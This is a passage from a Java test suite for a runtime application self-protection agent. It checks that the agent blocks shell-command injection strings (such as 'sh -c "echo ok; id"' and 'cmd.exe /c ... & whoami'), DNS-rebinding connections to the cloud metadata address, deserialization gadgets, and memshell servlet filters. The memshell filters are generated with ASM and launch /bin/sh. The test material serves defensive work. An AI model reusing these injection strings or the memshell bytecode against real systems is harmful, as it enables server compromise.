                                    RaspSecurityException.class,
                                    () ->
                                            SpelTestEvaluator.evaluateReflectiveCall(
                                                    expr, highRiskClass, "invoke"),
                                    "Expected block for high-risk class " + highRiskClass);
                    assertEquals("jvm.expr.stack_correlation", ex.getRuleId());
                }

                // Newly added expression engine package prefixes: Thymeleaf, Apache/Codehaus Groovy, BeanShell, javax.script.
                assertEquals(
                        Verdict.Action.ALLOW,
                        ThymeleafTestEvaluator.evaluateReflectiveCall(
                                        expr, "com.corp.UserView", "getDisplayName")
                                .action());
                assertThrows(
                        RaspSecurityException.class,
                        () ->
                                ThymeleafTestEvaluator.evaluateReflectiveCall(
                                        expr, "java.lang.Runtime", "exec"));
                assertThrows(
                        RaspSecurityException.class,
                        () ->
                                GroovyTestEvaluator.evaluateReflectiveCall(
                                        expr, "java.lang.ProcessBuilder", "start"));
                assertThrows(
                        RaspSecurityException.class,
                        () ->
                                CodehausGroovyTestEvaluator.evaluateReflectiveCall(
                                        expr, "java.lang.ClassLoader", "defineClass"));
                assertThrows(
                        RaspSecurityException.class,
                        () ->
                                BshTestEvaluator.evaluateReflectiveCall(
                                        expr, "java.lang.System", "load"));
                assertTrue(
                        ExpressionDetector.isExpressionEngineClass(
                                "javax.script.ScriptEngineManager"));
            }
        }
    }

    // =========================================================================
    // M-06 & L-03: Bounded stagedDumps (1024), checkRuntimeExec Shell Reassembly,
    //              and Post-DNS SSRF DNS-Rebinding Defense
    // =========================================================================

    @Test
    void m06AndL03_boundedStagedDumpsShellRuntimeExecAndPostDnsRebindingDefense() throws Exception {
        try (RaspRuntimeClient client = RaspRuntimeClient.createDefault()) {
            // --- M-06: MemshellTransformer.stagedDumps strictly capped at 1024 entries ---
            MemshellTransformer transformer = new MemshellTransformer(client);
            InMemoryTestClassLoader userLoader =
                    new InMemoryTestClassLoader(getClass().getClassLoader(), Collections.emptySet());
            byte[] shellBytes = generateCodelessFilterMemshell("com/evil/CappedShell", 0);

            final int totalClasses = MemshellTransformer.MAX_STAGED_DUMPS + 76; // 1100
            for (int i = 0; i < totalClasses; i++) {
                final String name = "com/evil/CappedShell_" + i;
                assertThrows(
                        RaspSecurityException.class,
                        () -> transformer.transform(userLoader, name, null, null, shellBytes));
            }
            Map<String, String> snapshot = transformer.stagedDumpIds();
            assertEquals(MemshellTransformer.MAX_STAGED_DUMPS, snapshot.size());
            assertFalse(snapshot.containsKey("com/evil/CappedShell_0"), "Oldest entry must be evicted");
            assertFalse(snapshot.containsKey("com/evil/CappedShell_75"), "Oldest 76 entries must be evicted");
            assertTrue(snapshot.containsKey("com/evil/CappedShell_76"));
            assertTrue(snapshot.containsKey("com/evil/CappedShell_" + (totalClasses - 1)));

            // --- M-06 / L-03: CommandInterceptor.checkRuntimeExec shell launcher reassembly ---
            CommandInterceptor cmd = new CommandInterceptor(client);
            RequestScope cmdScope =
                    RequestScope.builder()
                            .requestId("req-cmd-shell")
                            .traceparent(TEST_TRACEPARENT)
                            .method("POST")
                            .route("/api/run")
                            .addParam("ok; id")
                            .addParam("ok & whoami")
                            .build();
            try (ContextHolder.ScopeToken ignored = ContextHolder.enter(cmdScope)) {
                // Benign untainted shell exec allowed.
                assertEquals(
                        Verdict.Action.ALLOW, cmd.checkRuntimeExec("sh -c 'echo hello'").action());

                // Whitespace-split shell commands with -c / -ec / /c MUST be reassembled with viaShell=true!
                RaspSecurityException shEx =
                        assertThrows(
                                RaspSecurityException.class,
                                () -> cmd.checkRuntimeExec("sh -c 'echo ok; id'"));
                assertEquals("cmd.shell_injection", shEx.getRuleId());

                assertThrows(
                        RaspSecurityException.class,
                        () -> cmd.checkRuntimeExec("/bin/bash -c \"echo ok; id\""));
                assertThrows(
                        RaspSecurityException.class,
                        () -> cmd.checkRuntimeExec("dash -c 'echo ok; id'"));
                assertThrows(
                        RaspSecurityException.class,
                        () -> cmd.checkRuntimeExec("zsh -c 'echo ok; id'"));
                assertThrows(
                        RaspSecurityException.class,
                        () -> cmd.checkRuntimeExec("cmd.exe /c echo ok & whoami"));
                assertThrows(
                        RaspSecurityException.class,
                        () -> cmd.checkRuntimeExec("powershell -ec echo ok; id"));
            }

            // --- L-03: Post-DNS SsrfSocketInterceptor.checkConnect(InetSocketAddress) blocks DNS rebinding ---
            SsrfSocketInterceptor ssrf = new SsrfSocketInterceptor(client);
            String attackerDomain = "rebind.attacker.invalid";

            // Initial resolution returns public IP -> allowed.
            InetAddress publicIp =
                    InetAddress.getByAddress(attackerDomain, new byte[] {93, (byte) 184, (byte) 216, 34});
            assertEquals(
                    Verdict.Action.ALLOW,
                    ssrf.checkConnect(new InetSocketAddress(publicIp, 443)).action());

            // Pre-connect(2) rebound resolution points the same external hostname to IMDS 169.254.169.254 -> BLOCKED!
            InetAddress reboundImds =
                    InetAddress.getByAddress(
                            attackerDomain, new byte[] {(byte) 169, (byte) 254, (byte) 169, (byte) 254});
            RaspSecurityException imdsEx =
                    assertThrows(
                            RaspSecurityException.class,
                            () -> ssrf.checkConnect(new InetSocketAddress(reboundImds, 80)));
            assertEquals("ssrf.cloud_imds", imdsEx.getRuleId());

            // Pre-connect(2) rebound resolution points the same external hostname to loopback 127.0.0.1 -> BLOCKED!
            InetAddress reboundLoopback =
                    InetAddress.getByAddress(attackerDomain, new byte[] {127, 0, 0, 1});
            RaspSecurityException loopbackEx =
                    assertThrows(
                            RaspSecurityException.class,
                            () -> ssrf.checkConnect(new InetSocketAddress(reboundLoopback, 8080)));
            assertEquals("ssrf.loopback", loopbackEx.getRuleId());
        }
    }

    // =========================================================================
    // Deep-Stack Recursion Helpers (called by SpelTestEvaluator & DeepStackTestComparator)
    // =========================================================================

    public static Verdict bounceReflection(
            ExpressionDetector detector, String targetClass, String memberName, int remaining) {
        if (remaining <= 0) {
            return detector.checkReflectionInvoke(targetClass, memberName);
        }
        return bounceReflection(detector, targetClass, memberName, remaining - 1);
    }

    private static void bounceDeserCheck(DeserializationDetector detector, int remaining) {
        if (remaining <= 0) {
            detector.checkResolveClass(NonJdkProbeComparator.class);
            return;
        }
        bounceDeserCheck(detector, remaining - 1);
    }

    // =========================================================================
    // Test Helpers & ASM Bytecode Builders
    // =========================================================================

    private static Thread startVirtualOrPlatformThread(Runnable task) throws Exception {
        try {
            Method startVirtual = Thread.class.getMethod("startVirtualThread", Runnable.class);
            return (Thread) startVirtual.invoke(null, task);
        } catch (NoSuchMethodException jdk17Fallback) {
            Thread t = new Thread(task, "xdr-rasp-remediation-test");
            t.start();
            return t;
        }
    }

    private static boolean isVirtualThread(Thread thread) {
        try {
            Method isVirtual = Thread.class.getMethod("isVirtual");
            return Boolean.TRUE.equals(isVirtual.invoke(thread));
        } catch (ReflectiveOperationException ignored) {
            return false;
        }
    }

    private static byte[] serialize(Object obj) throws Exception {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        try (ObjectOutputStream oos = new ObjectOutputStream(baos)) {
            oos.writeObject(obj);
        }
        return baos.toByteArray();
    }

    private static byte[] generateCodelessFilterMemshell(String internalName, int extraClassFlags) {
        ClassWriter cw = new ClassWriter(ClassWriter.COMPUTE_MAXS);
        cw.visit(
                Opcodes.V17,
                Opcodes.ACC_PUBLIC | Opcodes.ACC_SUPER | extraClassFlags,
                internalName,
                null,
                "java/lang/Object",
                new String[] {"jakarta/servlet/Filter"});

        MethodVisitor init = cw.visitMethod(Opcodes.ACC_PUBLIC, "<init>", "()V", null, null);
        init.visitCode();
        init.visitVarInsn(Opcodes.ALOAD, 0);
        init.visitMethodInsn(Opcodes.INVOKESPECIAL, "java/lang/Object", "<init>", "()V", false);
        init.visitInsn(Opcodes.RETURN);
        init.visitMaxs(1, 1);
        init.visitEnd();

        MethodVisitor doFilter =
                cw.visitMethod(
                        Opcodes.ACC_PUBLIC,
                        "doFilter",
                        "(Ljava/lang/Object;Ljava/lang/Object;Ljava/lang/Object;)V",
                        null,
                        null);
        doFilter.visitCode();
        doFilter.visitTypeInsn(Opcodes.NEW, "java/lang/ProcessBuilder");
        doFilter.visitInsn(Opcodes.DUP);
        doFilter.visitInsn(Opcodes.ICONST_1);
        doFilter.visitTypeInsn(Opcodes.ANEWARRAY, "java/lang/String");
        doFilter.visitInsn(Opcodes.DUP);
        doFilter.visitInsn(Opcodes.ICONST_0);
        doFilter.visitLdcInsn("/bin/sh");
        doFilter.visitInsn(Opcodes.AASTORE);
        doFilter.visitMethodInsn(
                Opcodes.INVOKESPECIAL,
                "java/lang/ProcessBuilder",
                "<init>",
                "([Ljava/lang/String;)V",
                false);
        doFilter.visitMethodInsn(
                Opcodes.INVOKEVIRTUAL,
                "java/lang/ProcessBuilder",
                "start",
                "()Ljava/lang/Process;",
                false);
        doFilter.visitInsn(Opcodes.POP);
        doFilter.visitInsn(Opcodes.RETURN);
        doFilter.visitMaxs(6, 4);
        doFilter.visitEnd();

        cw.visitEnd();
        return cw.toByteArray();
    }

    /**
     * Generates a Java 17 class with an explicit branch (emitting a real {@code StackMapTable})
     * matching Spring's {@code AbstractHandlerMethodMapping#registerMapping}.
     */
    private static byte[] generateSpringMappingClassWithBranch() {
        String internalName = "org/springframework/web/servlet/handler/AbstractHandlerMethodMapping";
        ClassWriter cw = new ClassWriter(ClassWriter.COMPUTE_FRAMES);
        cw.visit(
                Opcodes.V17,
                Opcodes.ACC_PUBLIC | Opcodes.ACC_SUPER,
                internalName,
                null,
                "java/lang/Object",
                null);

        MethodVisitor init = cw.visitMethod(Opcodes.ACC_PUBLIC, "<init>", "()V", null, null);
        init.visitCode();
        init.visitVarInsn(Opcodes.ALOAD, 0);
        init.visitMethodInsn(Opcodes.INVOKESPECIAL, "java/lang/Object", "<init>", "()V", false);
        init.visitInsn(Opcodes.RETURN);
        init.visitMaxs(0, 0);
        init.visitEnd();

        MethodVisitor reg =
                cw.visitMethod(
                        Opcodes.ACC_PUBLIC,
                        "registerMapping",
                        "(Ljava/lang/Object;Ljava/lang/Object;Ljava/lang/reflect/Method;)Ljava/lang/String;",
                        null,
                        null);
        reg.visitCode();
        Label nonNull = new Label();
        reg.visitVarInsn(Opcodes.ALOAD, 1);
        reg.visitJumpInsn(Opcodes.IFNONNULL, nonNull);
        reg.visitLdcInsn("empty");
        reg.visitInsn(Opcodes.ARETURN);
        reg.visitLabel(nonNull);
        reg.visitLdcInsn("registered:");
        reg.visitVarInsn(Opcodes.ALOAD, 1);
        reg.visitMethodInsn(
                Opcodes.INVOKESTATIC,
                "java/lang/String",
                "valueOf",
                "(Ljava/lang/Object;)Ljava/lang/String;",
                false);
        reg.visitMethodInsn(
                Opcodes.INVOKEVIRTUAL,
                "java/lang/String",
                "concat",
                "(Ljava/lang/String;)Ljava/lang/String;",
                false);
        reg.visitInsn(Opcodes.ARETURN);
        reg.visitMaxs(0, 0);
        reg.visitEnd();

        cw.visitEnd();
        return cw.toByteArray();
    }

    private static byte[] generateJakartaServletContextInterface() {
        ClassWriter cw = new ClassWriter(ClassWriter.COMPUTE_MAXS);
        cw.visit(
                Opcodes.V17,
                Opcodes.ACC_PUBLIC | Opcodes.ACC_INTERFACE | Opcodes.ACC_ABSTRACT,
                "jakarta/servlet/ServletContext",
                null,
                "java/lang/Object",
                null);
        cw.visitMethod(
                        Opcodes.ACC_PUBLIC | Opcodes.ACC_ABSTRACT,
                        "addFilter",
                        "(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;",
                        null,
                        null)
                .visitEnd();
        cw.visitMethod(
                        Opcodes.ACC_PUBLIC | Opcodes.ACC_ABSTRACT,
                        "addServlet",
                        "(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;",
                        null,
                        null)
                .visitEnd();
        cw.visitEnd();
        return cw.toByteArray();
    }

    private static byte[] generateJakartaServletContextImpl() {
        ClassWriter cw = new ClassWriter(ClassWriter.COMPUTE_MAXS);
        cw.visit(
                Opcodes.V17,
                Opcodes.ACC_PUBLIC | Opcodes.ACC_SUPER,
                "com/corp/TestServletContextImpl",
                null,
                "java/lang/Object",
                new String[] {"jakarta/servlet/ServletContext"});

        MethodVisitor init = cw.visitMethod(Opcodes.ACC_PUBLIC, "<init>", "()V", null, null);
        init.visitCode();
        init.visitVarInsn(Opcodes.ALOAD, 0);
        init.visitMethodInsn(Opcodes.INVOKESPECIAL, "java/lang/Object", "<init>", "()V", false);
        init.visitInsn(Opcodes.RETURN);
        init.visitMaxs(1, 1);
        init.visitEnd();

        for (String[] spec :
                new String[][] {{"addFilter", "filter:"}, {"addServlet", "servlet:"}}) {
            MethodVisitor mv =
                    cw.visitMethod(
                            Opcodes.ACC_PUBLIC,
                            spec[0],
                            "(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;",
                            null,
                            null);
            mv.visitCode();
            mv.visitLdcInsn(spec[1]);
            mv.visitVarInsn(Opcodes.ALOAD, 1);
            mv.visitMethodInsn(
                    Opcodes.INVOKEVIRTUAL,
                    "java/lang/String",
                    "concat",
                    "(Ljava/lang/String;)Ljava/lang/String;",
                    false);
            mv.visitInsn(Opcodes.ARETURN);
            mv.visitMaxs(2, 3);
            mv.visitEnd();
        }
        cw.visitEnd();
        return cw.toByteArray();
    }

    private static byte[] generateInitialContextSubclass() {
        ClassWriter cw = new ClassWriter(ClassWriter.COMPUTE_MAXS);
        cw.visit(
                Opcodes.V17,
                Opcodes.ACC_PUBLIC | Opcodes.ACC_SUPER,
                "com/corp/TestInitialContextImpl",
                null,
                "javax/naming/InitialContext",
                null);

        MethodVisitor init =
                cw.visitMethod(
                        Opcodes.ACC_PUBLIC,
                        "<init>",
                        "()V",
                        null,
                        new String[] {"javax/naming/NamingException"});
        init.visitCode();
        init.visitVarInsn(Opcodes.ALOAD, 0);
        init.visitInsn(Opcodes.ICONST_1);
        init.visitMethodInsn(
                Opcodes.INVOKESPECIAL, "javax/naming/InitialContext", "<init>", "(Z)V", false);
        init.visitInsn(Opcodes.RETURN);
        init.visitMaxs(2, 1);
        init.visitEnd();

        MethodVisitor lookup =
                cw.visitMethod(
                        Opcodes.ACC_PUBLIC,
                        "lookup",
                        "(Ljava/lang/String;)Ljava/lang/Object;",
                        null,
                        new String[] {"javax/naming/NamingException"});
        lookup.visitCode();
        lookup.visitLdcInsn("resolved:");
        lookup.visitVarInsn(Opcodes.ALOAD, 1);
        lookup.visitMethodInsn(
                Opcodes.INVOKEVIRTUAL,
                "java/lang/String",
                "concat",
                "(Ljava/lang/String;)Ljava/lang/String;",
                false);
        lookup.visitInsn(Opcodes.ARETURN);
        lookup.visitMaxs(2, 2);
        lookup.visitEnd();

        cw.visitEnd();
        return cw.toByteArray();
    }

    private static byte[] generateObjectInputStreamSubclass() {
        ClassWriter cw = new ClassWriter(ClassWriter.COMPUTE_MAXS);
        cw.visit(
                Opcodes.V17,
                Opcodes.ACC_PUBLIC | Opcodes.ACC_SUPER,
                "com/corp/TestObjectInputStreamImpl",
                null,
                "java/io/ObjectInputStream",
                null);

        MethodVisitor init =
                cw.visitMethod(
                        Opcodes.ACC_PUBLIC,
                        "<init>",
                        "(Ljava/io/InputStream;)V",
                        null,
                        new String[] {"java/io/IOException"});
        init.visitCode();
        init.visitVarInsn(Opcodes.ALOAD, 0);
        init.visitVarInsn(Opcodes.ALOAD, 1);
        init.visitMethodInsn(
                Opcodes.INVOKESPECIAL,
                "java/io/ObjectInputStream",
                "<init>",
                "(Ljava/io/InputStream;)V",
                false);
        init.visitInsn(Opcodes.RETURN);
        init.visitMaxs(2, 2);
        init.visitEnd();

        MethodVisitor resolveClass =
                cw.visitMethod(
                        Opcodes.ACC_PROTECTED,
                        "resolveClass",
                        "(Ljava/io/ObjectStreamClass;)Ljava/lang/Class;",
                        null,
                        new String[] {"java/io/IOException", "java/lang/ClassNotFoundException"});
        resolveClass.visitCode();
        resolveClass.visitVarInsn(Opcodes.ALOAD, 0);
        resolveClass.visitVarInsn(Opcodes.ALOAD, 1);
        resolveClass.visitMethodInsn(
                Opcodes.INVOKESPECIAL,
                "java/io/ObjectInputStream",
                "resolveClass",
                "(Ljava/io/ObjectStreamClass;)Ljava/lang/Class;",
                false);
        resolveClass.visitInsn(Opcodes.ARETURN);
        resolveClass.visitMaxs(2, 2);
        resolveClass.visitEnd();

        MethodVisitor resolveProxyClass =
                cw.visitMethod(
                        Opcodes.ACC_PROTECTED,
                        "resolveProxyClass",
                        "([Ljava/lang/String;)Ljava/lang/Class;",
                        null,
                        new String[] {"java/io/IOException", "java/lang/ClassNotFoundException"});
        resolveProxyClass.visitCode();
        resolveProxyClass.visitVarInsn(Opcodes.ALOAD, 0);
        resolveProxyClass.visitVarInsn(Opcodes.ALOAD, 1);
        resolveProxyClass.visitMethodInsn(
                Opcodes.INVOKESPECIAL,
                "java/io/ObjectInputStream",
                "resolveProxyClass",
                "([Ljava/lang/String;)Ljava/lang/Class;",
                false);
        resolveProxyClass.visitInsn(Opcodes.ARETURN);
        resolveProxyClass.visitMaxs(2, 2);
        resolveProxyClass.visitEnd();

        cw.visitEnd();
        return cw.toByteArray();
    }

    // =========================================================================
    // REV-C03: Exempt Genuine JDK Dynamic Proxies; Block Attacker Proxy Subclasses
    // =========================================================================

    @Test
    void revC03_jdkDynamicProxyExemptedWhileAttackerProxySubclassBlocked() {
        try (RaspRuntimeClient client = RaspRuntimeClient.createDefault()) {
            MemshellTransformer transformer = new MemshellTransformer(client);
            InMemoryTestClassLoader userLoader =
                    new InMemoryTestClassLoader(getClass().getClassLoader(), Collections.emptySet());

            // Bytecode extending java/lang/reflect/Proxy AND containing memshell indicators so
            // any failure to exempt triggers an immediate RaspSecurityException.
            byte[] proxyClassBytes =
                    generateProxySubclassWithMemshellBody("jdk/proxy2/$Proxy99");
            byte[] attackerProxyBytes =
                    generateProxySubclassWithMemshellBody("com/evil/SpoofedProxyFilter");

            RequestScope scope =
                    RequestScope.builder()
                            .requestId("req-rev-c03")
                            .traceparent(TEST_TRACEPARENT)
                            .method("POST")
                            .route("/api/proxy")
                            .build();

            try (ContextHolder.ScopeToken ignored = ContextHolder.enter(scope)) {
                // 1. Genuine JDK Proxy generation stack (`Proxy.newProxyInstance` -> `ProxyBuilder`)
                //    MUST exempt the generated proxy class even on an application ClassLoader.
                AtomicBoolean transformCheckedOnProxyStack = new AtomicBoolean(false);
                AtomicReference<Throwable> proxyStackFailure = new AtomicReference<>();
                ClassLoader proxyObservingLoader =
                        new ClassLoader(getClass().getClassLoader()) {
                            @Override
                            protected Class<?> loadClass(String name, boolean resolve)
                                    throws ClassNotFoundException {
                                if ("java.lang.Runnable".equals(name)
                                        && transformCheckedOnProxyStack.compareAndSet(false, true)) {
                                    try {
                                        byte[] result =
                                                transformer.transform(
                                                        this,
                                                        "jdk/proxy2/$Proxy99",
                                                        null,
                                                        null,
                                                        proxyClassBytes);
                                        assertNull(
                                                result,
                                                "Genuine JDK dynamic proxy must be exempted");
                                    } catch (Throwable t) {
                                        proxyStackFailure.set(t);
                                    }
                                }
                                return super.loadClass(name, resolve);
                            }
                        };

                Object proxy =
                        Proxy.newProxyInstance(
                                proxyObservingLoader,
                                new Class<?>[] {Runnable.class},
                                (p, m, a) -> null);
                assertNotNull(proxy);
                assertTrue(
                        transformCheckedOnProxyStack.get(),
                        "Expected Proxy.newProxyInstance to trigger ClassLoader.loadClass");
                assertNull(
                        proxyStackFailure.get(),
                        () ->
                                "Genuine JDK dynamic proxy was erroneously blocked: "
                                        + proxyStackFailure.get());
                assertNull(transformer.lastStagedDumpId());

                // 2. Arbitrary attacker class extending java/lang/reflect/Proxy outside ProxyGenerator
                //    MUST NOT be exempted and MUST be blocked!
                RaspSecurityException directEx =
                        assertThrows(
                                RaspSecurityException.class,
                                () ->
                                        transformer.transform(
                                                userLoader,
                                                "com/evil/SpoofedProxyFilter",
                                                null,
                                                null,
                                                attackerProxyBytes));
                assertEquals("jvm.memshell.bytecode", directEx.getRuleId());

                // 3. Attacker defining a Proxy subclass from INSIDE a normal proxied method call
                //    (e.g. Spring AOP proxy on stack, NOT ProxyGenerator) MUST STILL be blocked!
                Runnable proxiedEndpoint =
                        (Runnable)
                                Proxy.newProxyInstance(
                                        userLoader,
                                        new Class<?>[] {Runnable.class},
                                        (p, m, a) -> {
                                            transformer.transform(
                                                    userLoader,
                                                    "com/evil/InAopProxyFilter",
                                                    null,
                                                    null,
                                                    generateProxySubclassWithMemshellBody(
                                                            "com/evil/InAopProxyFilter"));
                                            return null;
                                        });
                RaspSecurityException inProxyCallEx =
                        assertThrows(RaspSecurityException.class, proxiedEndpoint::run);
                assertEquals("jvm.memshell.bytecode", inProxyCallEx.getRuleId());
            }
        }
    }

    // =========================================================================
    // REV-H11: resolveClass (osc.forClass() == null, zero <clinit>) & resolveProxyClass
    // =========================================================================

    @Test
    void revH11_resolveClassWithoutInitDetectsRenamedGadgetAndResolveProxyClassBlocks()
            throws Exception {
        try (RaspRuntimeClient client = RaspRuntimeClient.createDefault()) {
            SpyDispatcher.register(RaspPremain.createSpyListener(client));
            MemshellTransformer transformer = new MemshellTransformer(client);

            // 1. Verify real JDK ObjectInputStream.class weaves BOTH resolveClass & resolveProxyClass.
            try (InputStream oisStream =
                    ClassLoader.getSystemResourceAsStream("java/io/ObjectInputStream.class")) {
                assertNotNull(oisStream);
                byte[] oisOriginal = oisStream.readAllBytes();
                byte[] oisWoven =
                        transformer.transform(
                                null,
                                "java/io/ObjectInputStream",
                                ObjectInputStream.class,
                                null,
                                oisOriginal);
                assertNotNull(oisWoven);
                assertTrue(
                        methodContainsSpyOnMethodEntry(oisWoven, "resolveClass"),
                        "Expected SpyDispatcher.onMethodEntry inside ObjectInputStream#resolveClass");
                assertTrue(
                        methodContainsSpyOnMethodEntry(oisWoven, "resolveProxyClass"),
                        "Expected SpyDispatcher.onMethodEntry inside ObjectInputStream#resolveProxyClass");
            }

            ProtectionDomain backedPd = RaspAuditRemediationTest.class.getProtectionDomain();
            InMemoryTestClassLoader oisLoader =
                    new InMemoryTestClassLoader(
                            getClass().getClassLoader(),
                            Set.of("com/corp/TestObjectInputStreamImpl"));
            byte[] oisWoven =
                    transformer.transform(
                            oisLoader,
                            "com/corp/TestObjectInputStreamImpl",
                            null,
                            backedPd,
                            generateObjectInputStreamSubclass());
            assertNotNull(oisWoven);
            Class<?> wovenOisCls =
                    oisLoader.define("com.corp.TestObjectInputStreamImpl", oisWoven);

            // 2. Serialize a renamed Serializable Templates subclass in a throwaway ClassLoader
            //    (so our target loader's copy has NEVER been initialized!).
            String renamedGadgetBinary = "com.corp.LazyRenamedTemplatesGadget";
            String renamedGadgetInternal = "com/corp/LazyRenamedTemplatesGadget";
            InMemoryTestClassLoader producerLoader =
                    new InMemoryTestClassLoader(getClass().getClassLoader(), Collections.emptySet());
            Class<?> producerCls =
                    producerLoader.define(
                            renamedGadgetBinary,
                            generateSerializableTemplatesSubclass(renamedGadgetInternal, false));
            byte[] serializedRenamedGadget =
                    serialize(producerCls.getDeclaredConstructor().newInstance());

            // Define the gadget class WITH a <clinit> sentinel in an isolated ClassLoader
            // WITHOUT initializing it.
            InMemoryTestClassLoader consumerLoader =
                    new InMemoryTestClassLoader(getClass().getClassLoader(), Collections.emptySet());
            consumerLoader.define(
                    renamedGadgetBinary,
                    generateSerializableTemplatesSubclass(renamedGadgetInternal, true));
            assertFalse(LAZY_GADGET_CLINIT_RAN.get(), "Sanity check: <clinit> must not have run");

            RequestScope scope =
                    RequestScope.builder()
                            .requestId("req-rev-h11")
                            .traceparent(TEST_TRACEPARENT)
                            .method("POST")
                            .route("/api/deserialize")
                            .build();

            ClassLoader prevTccl = Thread.currentThread().getContextClassLoader();
            try (ContextHolder.ScopeToken ignored = ContextHolder.enter(scope)) {
                Thread.currentThread().setContextClassLoader(consumerLoader);

                // During ObjectInputStream#resolveClass entry hook, osc.forClass() is ALWAYS null.
                // AgentSpyListener must resolve via Class.forName(name, false, loader), detect
                // javax.xml.transform.Templates in hierarchy, and block WITHOUT running <clinit>!
                Object oisInst =
                        wovenOisCls
                                .getDeclaredConstructor(InputStream.class)
                                .newInstance(new ByteArrayInputStream(serializedRenamedGadget));
                try (ObjectInputStream ois = (ObjectInputStream) oisInst) {
                    RaspSecurityException gadgetEx =
                            assertThrows(RaspSecurityException.class, ois::readObject);
                    assertEquals("jvm.deser.gadget_hierarchy", gadgetEx.getRuleId());
                }
                assertFalse(
                        LAZY_GADGET_CLINIT_RAN.get(),
                        "resolveClass entry hook MUST NOT trigger target class <clinit>");

                // 3. ObjectInputStream#resolveProxyClass entry hook MUST block gadget proxy interfaces!
                SerializableInvocationHandler serHandler = new SerializableInvocationHandler();
                Object templatesProxy =
                        Proxy.newProxyInstance(
                                getClass().getClassLoader(),
                                new Class<?>[] {
                                    javax.xml.transform.Templates.class, Serializable.class
                                },
                                serHandler);
                byte[] serializedTemplatesProxy = serialize(templatesProxy);

                Object proxyOisInst =
                        wovenOisCls
                                .getDeclaredConstructor(InputStream.class)
                                .newInstance(new ByteArrayInputStream(serializedTemplatesProxy));
                try (ObjectInputStream ois = (ObjectInputStream) proxyOisInst) {
                    RaspSecurityException proxyEx =
                            assertThrows(RaspSecurityException.class, ois::readObject);
                    assertEquals("jvm.deser.proxy_gadget", proxyEx.getRuleId());
                }

                // 4. Benign proxy interface list (`java.lang.Runnable`) passes resolveProxyClass
                //    entry hook cleanly without triggering `jvm.deser.proxy_gadget`.
                SpyDispatcher.onMethodEntry(
                        "java/io/ObjectInputStream",
                        "resolveProxyClass",
                        "([Ljava/lang/String;)Ljava/lang/Class;",
                        new Object[] {null, new String[] {"java.lang.Runnable"}});

                // Deserializing a Proxy whose InvocationHandler is serializable passes
                // resolveProxyClass (not `jvm.deser.proxy_gadget`) and is instead caught at
                // resolveClass on the InvocationHandler field (`jvm.deser.gadget_hierarchy`).
                Object benignProxy =
                        Proxy.newProxyInstance(
                                getClass().getClassLoader(),
                                new Class<?>[] {Runnable.class, Serializable.class},
                                serHandler);
                byte[] serializedBenignProxy = serialize(benignProxy);
                Object benignOisInst =
                        wovenOisCls
                                .getDeclaredConstructor(InputStream.class)
                                .newInstance(new ByteArrayInputStream(serializedBenignProxy));
                try (ObjectInputStream ois = (ObjectInputStream) benignOisInst) {
                    RaspSecurityException handlerEx =
                            assertThrows(RaspSecurityException.class, ois::readObject);
                    assertEquals("jvm.deser.gadget_hierarchy", handlerEx.getRuleId());
                }
            } finally {
                Thread.currentThread().setContextClassLoader(prevTccl);
            }
        }
    }

    private static byte[] generateProxySubclassWithMemshellBody(String internalName) {
        ClassWriter cw = new ClassWriter(ClassWriter.COMPUTE_MAXS);
        cw.visit(
                Opcodes.V17,
                Opcodes.ACC_PUBLIC | Opcodes.ACC_FINAL | Opcodes.ACC_SUPER,
                internalName,
                null,
                "java/lang/reflect/Proxy",
                new String[] {"jakarta/servlet/Filter"});

        MethodVisitor init =
                cw.visitMethod(
                        Opcodes.ACC_PUBLIC,
                        "<init>",
                        "(Ljava/lang/reflect/InvocationHandler;)V",
                        null,
                        null);
        init.visitCode();
        init.visitVarInsn(Opcodes.ALOAD, 0);
        init.visitVarInsn(Opcodes.ALOAD, 1);
        init.visitMethodInsn(
                Opcodes.INVOKESPECIAL,
                "java/lang/reflect/Proxy",
                "<init>",
                "(Ljava/lang/reflect/InvocationHandler;)V",
                false);
        init.visitInsn(Opcodes.RETURN);
        init.visitMaxs(2, 2);
        init.visitEnd();

        MethodVisitor doFilter =
                cw.visitMethod(
                        Opcodes.ACC_PUBLIC,
                        "doFilter",
                        "(Ljava/lang/Object;Ljava/lang/Object;Ljava/lang/Object;)V",
                        null,
                        null);
        doFilter.visitCode();
        doFilter.visitTypeInsn(Opcodes.NEW, "java/lang/ProcessBuilder");
        doFilter.visitInsn(Opcodes.DUP);
        doFilter.visitInsn(Opcodes.ICONST_0);
        doFilter.visitTypeInsn(Opcodes.ANEWARRAY, "java/lang/String");
        doFilter.visitMethodInsn(
                Opcodes.INVOKESPECIAL,
                "java/lang/ProcessBuilder",
                "<init>",
                "([Ljava/lang/String;)V",
                false);
        doFilter.visitMethodInsn(
                Opcodes.INVOKEVIRTUAL,
                "java/lang/ProcessBuilder",
                "start",
                "()Ljava/lang/Process;",
                false);
        doFilter.visitInsn(Opcodes.POP);
        doFilter.visitInsn(Opcodes.RETURN);
        doFilter.visitMaxs(4, 4);
        doFilter.visitEnd();

        cw.visitEnd();
        return cw.toByteArray();
    }

    private static byte[] generateSerializableTemplatesSubclass(
            String internalName, boolean withClinitSentinel) {
        ClassWriter cw = new ClassWriter(ClassWriter.COMPUTE_MAXS);
        cw.visit(
                Opcodes.V17,
                Opcodes.ACC_PUBLIC | Opcodes.ACC_SUPER,
                internalName,
                null,
                "java/lang/Object",
                new String[] {"javax/xml/transform/Templates", "java/io/Serializable"});

        cw.visitField(
                        Opcodes.ACC_PRIVATE | Opcodes.ACC_STATIC | Opcodes.ACC_FINAL,
                        "serialVersionUID",
                        "J",
                        null,
                        1L)
                .visitEnd();

        if (withClinitSentinel) {
            MethodVisitor clinit = cw.visitMethod(Opcodes.ACC_STATIC, "<clinit>", "()V", null, null);
            clinit.visitCode();
            clinit.visitFieldInsn(
                    Opcodes.GETSTATIC,
                    "io/xdr/rasp/RaspAuditRemediationTest",
                    "LAZY_GADGET_CLINIT_RAN",
                    "Ljava/util/concurrent/atomic/AtomicBoolean;");
            clinit.visitInsn(Opcodes.ICONST_1);
            clinit.visitMethodInsn(
                    Opcodes.INVOKEVIRTUAL,
                    "java/util/concurrent/atomic/AtomicBoolean",
                    "set",
                    "(Z)V",
                    false);
            clinit.visitInsn(Opcodes.RETURN);
            clinit.visitMaxs(2, 0);
            clinit.visitEnd();
        }

        MethodVisitor init = cw.visitMethod(Opcodes.ACC_PUBLIC, "<init>", "()V", null, null);
        init.visitCode();
        init.visitVarInsn(Opcodes.ALOAD, 0);
